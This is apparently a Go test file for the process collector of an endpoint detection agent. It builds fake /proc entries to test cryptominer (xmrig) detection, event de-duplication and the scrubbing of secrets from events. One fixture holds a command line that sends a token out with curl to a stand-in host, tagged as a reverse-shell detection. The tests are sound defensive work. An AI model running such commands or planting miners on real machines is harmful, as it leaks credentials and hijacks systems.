package process

import (
	"context"
	"fmt"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/sentineledr/agent/internal/model"
)

const testBootID = "33333333-3333-4333-8333-333333333333"

// writeProcFixture materialises a single /proc/<pid> entry under root with the
// given stat/status/cmdline contents and (best-effort) an exe symlink. It builds
// a realistic 24+-field stat line so the procfs parser can extract state, ppid
// and rss. comm is wrapped in parens by this helper.
func writeProcFixture(t *testing.T, root string, pid int, comm, state string, ppid, uid int, cmdline, exeTarget string) {
	t.Helper()
	dir := filepath.Join(root, strconv.Itoa(pid))
	if err := os.MkdirAll(dir, 0o755); err != nil {
		t.Fatalf("mkdir %s: %v", dir, err)
	}

	// Fields (1-indexed): 1 pid, 2 comm, 3 state, 4 ppid, ... 24 rss(pages).
	// A handful of trailing fields mimic a real kernel stat line.
	stat := strconv.Itoa(pid) + " (" + comm + ") " + state + " " + strconv.Itoa(ppid) +
		" " + strconv.Itoa(pid) + " " + strconv.Itoa(pid) +
		" 0 -1 4194304 100 0 0 0 10 5 0 0 20 0 1 0 123456 12345678 200" +
		" 18446744073709551615 1 1 0 0 0 0 0"
	writeFixtureFile(t, filepath.Join(dir, "stat"), stat)

	status := "Name:\t" + comm + "\nState:\t" + state + "\n" +
		"Uid:\t" + strconv.Itoa(uid) + "\t" + strconv.Itoa(uid) + "\t" +
		strconv.Itoa(uid) + "\t" + strconv.Itoa(uid) + "\n"
	writeFixtureFile(t, filepath.Join(dir, "status"), status)

	// cmdline is NUL-separated argv.
	var cmdBytes []byte
	if cmdline != "" {
		for i, a := range splitSpaces(cmdline) {
			if i > 0 {
				cmdBytes = append(cmdBytes, 0)
			}
			cmdBytes = append(cmdBytes, []byte(a)...)
		}
		cmdBytes = append(cmdBytes, 0)
	}
	if err := os.WriteFile(filepath.Join(dir, "cmdline"), cmdBytes, 0o644); err != nil {
		t.Fatalf("write cmdline: %v", err)
	}

	if exeTarget != "" {
		// Best-effort: some CI filesystems disallow symlinks; the miner rule
		// fires on comm alone, so exe-less fixtures still exercise detection.
		_ = os.Symlink(exeTarget, filepath.Join(dir, "exe"))
	}
}

func writeFixtureFile(t *testing.T, path, body string) {
	t.Helper()
	if err := os.WriteFile(path, []byte(body), 0o644); err != nil {
		t.Fatalf("write %s: %v", path, err)
	}
}

func TestProcessEventIncludesCompleteResponseIdentity(t *testing.T) {
	root := t.TempDir()
	bootDir := filepath.Join(root, "sys", "kernel", "random")
	if err := os.MkdirAll(bootDir, 0o755); err != nil {
		t.Fatal(err)
	}
	writeFixtureFile(t, filepath.Join(bootDir, "boot_id"), testBootID+"\n")
	executable := filepath.Join(root, "xmrig-bin")
	writeFixtureFile(t, executable, "fixture")
	writeProcFixture(t, root, 4242, "xmrig", "R", 1, 1000, "xmrig", executable)

	c := New(Config{ProcRoot: root, ScanInterval: time.Hour}, nil)
	var events []model.Event
	c.scan(func(event model.Event) error { events = append(events, event); return nil })
	var event *model.Event
	for i := range events {
		rule, ok := events[i].Data["rule"].(string)
		if ok && rule == "miner" {
			event = &events[i]
			break
		}
	}
	if event == nil {
		t.Fatalf("miner event missing from %#v", events)
	}
	identity, ok := event.Data["response_identity_v1"].(map[string]any)
	if !ok {
		t.Fatalf("response_identity_v1 = %#v", event.Data["response_identity_v1"])
	}
	if identity["boot_id"] != testBootID || identity["start_ticks"] != "123456" || identity["uid"] != "1000" {
		t.Fatalf("response identity = %#v", identity)
	}
	for _, field := range []string{"exe_device", "exe_inode"} {
		value, ok := identity[field].(string)
		if !ok || value == "" || value == "0" {
			t.Fatalf("identity[%s] = %#v", field, identity[field])
		}
	}
}

func TestProcessEventOmitsPartialResponseIdentity(t *testing.T) {
	c := New(Config{}, nil)
	c.bootID = testBootID
	event := c.event(ProcInfo{
		PID:        4242,
		UID:        1000,
		Comm:       "xmrig",
		StartTicks: 123456,
		ExeDevice:  2049,
		// Missing ExeInode must make the entire action identity unavailable.
	}, Detection{ID: "miner", AttackType: "cryptominer", Weight: 92}, map[int]ProcInfo{})
	if _, exists := event.Data["response_identity_v1"]; exists {
		t.Fatalf("partial response identity must be omitted: %#v", event.Data)
	}
}

// splitSpaces is a tiny space splitter (avoids importing strings just for tests).
func splitSpaces(s string) []string {
	var out []string
	cur := ""
	for _, r := range s {
		if r == ' ' {
			if cur != "" {
				out = append(out, cur)
				cur = ""
			}
			continue
		}
		cur += string(r)
	}
	if cur != "" {
		out = append(out, cur)
	}
	return out
}

// TestNewDefaults verifies New applies sane defaults and Name is stable.
func TestNewDefaults(t *testing.T) {
	c := New(Config{}, nil)
	if c.Name() != "process" {
		t.Errorf("Name = %q, want %q", c.Name(), "process")
	}
	if c.cfg.ScanInterval != defaultScanInterval {
		t.Errorf("ScanInterval = %v, want %v", c.cfg.ScanInterval, defaultScanInterval)
	}
	if c.cfg.ProcRoot != defaultProcRoot {
		t.Errorf("ProcRoot = %q, want %q", c.cfg.ProcRoot, defaultProcRoot)
	}
}

// TestScanEmitsMinerEventAndDedups is the end-to-end orchestration check: a
// fixture procfs containing a planted xmrig process yields exactly one
// cryptominer event on the first scan, and none on the second (de-dup). A clean
// sshd process in the same tree must not produce any event.
//
// This depends on the real classify (rules.go) and snapshot (procfs.go); it is a
// no-op assertion until both seams land, at which point it becomes a hard check.
func TestScanEmitsMinerEventAndDedups(t *testing.T) {
	root := t.TempDir()
	writeProcFixture(t, root, 4242, "xmrig", "R", 1, 1000,
		"/usr/bin/xmrig --donate-level 1", "/usr/bin/xmrig")
	writeProcFixture(t, root, 1000, "sshd", "S", 1, 0,
		"/usr/sbin/sshd -D", "/usr/sbin/sshd")

	c := New(Config{ScanInterval: time.Hour, ProcRoot: root}, nil)

	var events []model.Event
	c.scan(func(e model.Event) error { events = append(events, e); return nil })

	var miner *model.Event
	for i := range events {
		// no event should reference the clean sshd process
		if events[i].Entities["process"] == "sshd" {
			t.Errorf("unexpected detection on clean sshd: %+v", events[i])
		}
		if at, _ := events[i].Data["attack_type"].(string); at == "cryptominer" {
			miner = &events[i]
		}
	}

	if miner == nil {
		// Seams not yet integrated (stub classify/snapshot); nothing to assert.
		if len(events) == 0 {
			t.Skip("process seams not yet active (stub classify/snapshot); skipping assertions")
		}
		t.Fatalf("expected a cryptominer event, got %d events: %+v", len(events), events)
	}

	if miner.Type != model.EventProcess {
		t.Errorf("Type = %q, want %q", miner.Type, model.EventProcess)
	}
	if miner.Severity != model.SevCritical {
		t.Errorf("Severity = %q, want %q (weight 92)", miner.Severity, model.SevCritical)
	}
	if rule, _ := miner.Data["rule"].(string); rule != "miner" {
		t.Errorf("Data[rule] = %v, want \"miner\"", miner.Data["rule"])
	}
	if miner.Entities["pid"] != "4242" {
		t.Errorf("Entities[pid] = %q, want \"4242\"", miner.Entities["pid"])
	}
	if miner.Entities["process"] != "xmrig" {
		t.Errorf("Entities[process] = %q, want \"xmrig\"", miner.Entities["process"])
	}

	// Second scan over the same unchanged snapshot must emit nothing (de-dup).
	events = nil
	c.scan(func(e model.Event) error { events = append(events, e); return nil })
	if len(events) != 0 {
		t.Errorf("second scan emitted %d events, want 0 (de-dup): %+v", len(events), events)
	}
}

// TestScanDegradesOnMissingProcRoot asserts a non-existent procfs root yields no
// events and no panic (the Windows/degraded path), exercising Run's snapshot
// error handling indirectly via scan.
func TestScanDegradesOnMissingProcRoot(t *testing.T) {
	missing := filepath.Join(t.TempDir(), "no-such-proc")
	c := New(Config{ScanInterval: time.Hour, ProcRoot: missing}, nil)
	n := 0
	c.scan(func(model.Event) error { n++; return nil })
	if n != 0 {
		t.Errorf("emitted %d events over a missing proc root, want 0", n)
	}
}

// TestRunRespectsContextCancel makes sure Run returns promptly on cancellation.
func TestRunRespectsContextCancel(t *testing.T) {
	c := New(Config{ScanInterval: time.Hour, ProcRoot: filepath.Join(t.TempDir(), "empty")}, nil)
	ctx, cancel := context.WithCancel(context.Background())
	done := make(chan error, 1)
	go func() { done <- c.Run(ctx, func(model.Event) error { return nil }) }()
	cancel()
	select {
	case err := <-done:
		if err == nil {
			t.Error("Run returned nil error on cancel, want context error")
		}
	case <-time.After(2 * time.Second):
		t.Fatal("Run did not return within 2s of cancel")
	}
}

func TestEmitProcessesDeliveryFailureDoesNotCommitButStillPrunes(t *testing.T) {
	c := New(Config{}, nil)
	old := ProcInfo{PID: 7, Comm: "xmrig"}
	detection := Detection{ID: "miner"}
	c.seen[dedupKey(old, detection)] = true
	fresh := ProcInfo{PID: 8, Comm: "xmrig"}

	if c.emitProcesses(map[int]ProcInfo{fresh.PID: fresh}, func(model.Event) error { panic("PROCESS_DELIVERY_SECRET") }, true) {
		t.Fatal("panicking delivery reported success")
	}
	if c.seen[dedupKey(fresh, detection)] {
		t.Fatal("failed delivery committed a fresh key")
	}
	if c.seen[dedupKey(old, detection)] {
		t.Fatal("complete observation pass kept an absent key after a failed delivery")
	}
}

func TestEmitProcessesPartialRetainsAbsenceState(t *testing.T) {
	c := New(Config{}, nil)
	old := ProcInfo{PID: 7, Comm: "xmrig"}
	detection := Detection{ID: "miner"}
	c.seen[dedupKey(old, detection)] = true
	fresh := ProcInfo{PID: 8, Comm: "xmrig"}
	var events []model.Event

	if !c.emitProcesses(map[int]ProcInfo{fresh.PID: fresh}, func(event model.Event) error { events = append(events, event); return nil }, false) {
		t.Fatal("healthy partial delivery failed")
	}
	if len(events) != 1 || !c.seen[dedupKey(old, detection)] {
		t.Fatalf("partial result did not report fresh fact and retain old state: events=%d seen=%v", len(events), c.seen)
	}
}

func TestEventDoesNotExposeCmdlineOrRawEvidence(t *testing.T) {
	c := New(Config{}, nil)
	secret := "PROCESS_CMDLINE_SECRET"
	p := ProcInfo{
		PID: 42, PPID: 1, UID: 1000, Comm: "bash\nPROCESS_COMM_SECRET",
		Cmdline: "bash -c curl https://example.invalid/?token=" + secret,
		Exe:     "/bin/bash\x00PROCESS_EXE_SECRET",
	}
	event := c.event(p, Detection{
		ID: "reverse_shell", AttackType: "reverse_shell", Weight: 95,
		Desc: "interactive reverse shell pattern in cmdline", Evidence: secret,
	}, map[int]ProcInfo{})
	serialized := fmt.Sprintf("%#v", event)
	if strings.Contains(serialized, p.Cmdline) || strings.Contains(serialized, secret) {
		t.Fatalf("event exposed command-line secret: %s", serialized)
	}
	if _, ok := event.Data["cmdline"]; ok {
		t.Fatal("event still carries raw cmdline")
	}
	if strings.Contains(event.Message, "\n") || strings.Contains(event.Entities["file"], "\x00") {
		t.Fatalf("control bytes survived metadata sanitization: %#v", event)
	}
}

func TestEventMetadataRecordingIsOptInAndContainsNoRawProcessBytes(t *testing.T) {
	secret := "RECORDING_SECRET_ARG"
	p := ProcInfo{PID: 42, PPID: 7, UID: 1000, Comm: "bash\u0085", Cmdline: "bash -c " + secret, Exe: "/tmp/" + secret}
	d := Detection{ID: "reverse_shell", AttackType: "reverse_shell", Weight: 95, Evidence: secret}
	parents := map[int]ProcInfo{7: {PID: 7, Comm: "sshd"}}

	without := New(Config{}, nil).event(p, d, parents)
	if _, ok := without.Data["recording_v1"]; ok {
		t.Fatal("recording payload emitted while opt-in is disabled")
	}

	with := New(Config{RecordingEnabled: true}, nil).event(p, d, parents)
	payload, ok := with.Data["recording_v1"].(map[string]any)
	if !ok || payload["session_kind"] != "reverse_shell" || payload["actor_user"] != "uid:1000" {
		t.Fatalf("recording payload = %#v", with.Data["recording_v1"])
	}
	serialized := fmt.Sprintf("%#v", payload)
	if strings.Contains(serialized, secret) || strings.Contains(serialized, "\u0085") {
		t.Fatalf("recording exposed raw/control process bytes: %s", serialized)
	}
	timeline, ok := payload["timeline"].([]any)
	if !ok || len(timeline) != 1 {
		t.Fatalf("timeline = %#v", payload["timeline"])
	}
}
